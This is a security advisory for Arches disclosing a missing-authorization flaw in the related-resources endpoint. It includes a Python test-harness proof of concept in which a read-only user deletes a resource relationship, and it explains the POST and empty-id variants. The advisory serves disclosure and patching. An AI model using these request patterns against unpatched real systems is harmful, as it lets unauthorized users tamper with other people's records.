---
title: Missing authorization lets any user alter resource relationships
summary: Any Arches user who can read one resource type can create, rewrite or delete the relationships between records they aren't allowed to edit.
ghsa: GHSA-8wfm-5r62-xfw2
repo: archesproject/arches
severity: medium
cwes: [CWE-862]
ecosystem: pypi
packages:
  - { name: arches, affected: '<= 7.6.26', patched: 7.6.27 }
  - { name: arches, affected: '<= 8.1.5', patched: 8.1.6 }
fixes:
  - https://github.com/archesproject/arches/pull/13060
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: aarongundel, role: remediation_developer }
  - { login: chiatt, role: remediation_reviewer }
timeline:
  - { date: 2026-10-09, event: reported }
  - { date: 2026-10-26, event: patched }
  - { date: 2026-10-27, event: released, note: 7.6.27 }
  - { date: 2026-10-28, event: released, note: 8.1.6 }
  - { date: 2026-10-28, event: published }
links:
  - { label: 8.1.6 release notes, url: 'https://github.com/archesproject/arches/releases/tag/8.1.6' }
  - { label: 7.6.27 release notes, url: 'https://github.com/archesproject/arches/releases/tag/7.6.27' }
---

## Summary

`RelatedResourcesView` (`POST`/`DELETE /resource/related/<resourceid>`) is the backend for the related-resources panel. Its only authorization is a class-level read check (`@method_decorator(can_read_resource_instance)`) keyed on the URL `resourceid`, but every record it touches is identified by a primary key taken from the request body. So any authenticated user who can read a single resource type can create, rewrite, or delete arbitrary `ResourceXResource` relationships by id, without `change` or `delete` permission on the resources involved.

## Proof of concept

Reproduced against arches 8.1.5 (`pip install arches==8.1.5`) with the project's own test harness, under the default `arches_default_allow` framework. The user `ben` is granted only `view_resourceinstance` on the resource, so he can read it but not edit it, yet he still deletes one of its relationships:

```python
class RelatedResourcesAuthZTest(ArchesPermissionFrameworkTestCase):
    FRAMEWORK = ArchesDefaultAllowPermissionFramework

    def test_reader_deletes_relationship_without_edit_permission(self):
        other = Resource.objects.create(graph_id=self.resource.graph_id)
        relationship = models.ResourceXResource.objects.create(
            from_resource=self.resource, to_resource=other, relationshiptype="example"
        )
        self.framework.assign_perm("view_resourceinstance", self.group, self.resource)
        self.assertTrue(self.framework.user_can_read_resource(self.user, str(self.resource.pk)))
        self.assertFalse(self.framework.user_can_edit_resource(self.user, str(self.resource.pk)))
        self.client.force_login(self.user)
        url = reverse("related_resources", kwargs={"resourceid": str(self.resource.pk)})
        self.client.delete(f"{url}?resourcexids[]={relationship.pk}&root_resourceinstanceid={self.resource.pk}")
        self.assertFalse(models.ResourceXResource.objects.filter(pk=relationship.pk).exists())
```

The relationship is gone even though `user_can_edit_resource` returns `False` for the caller. The `POST` path behaves the same way: `relationship_ids[]` from the body are looked up by primary key and rewritten with no edit check, and new relationships are created from a body-supplied `root_resourceinstanceid`.

## Impact

A read-only user can tamper with a record's relationships: forge links, rewrite relationship type and notes, or sever existing relationships on resources they can't edit. The `can_read_resource_instance` guard also accepts an empty URL id, so the read check can be satisfied by read access to any one resource type. It's the same missing-per-instance-authorization class as GHSA-38g3-wx5w-9fqg (tile edit bypass), on a different endpoint, and the other mutating views in this module gate on `can_edit_resource_instance` rather than the read decorator.
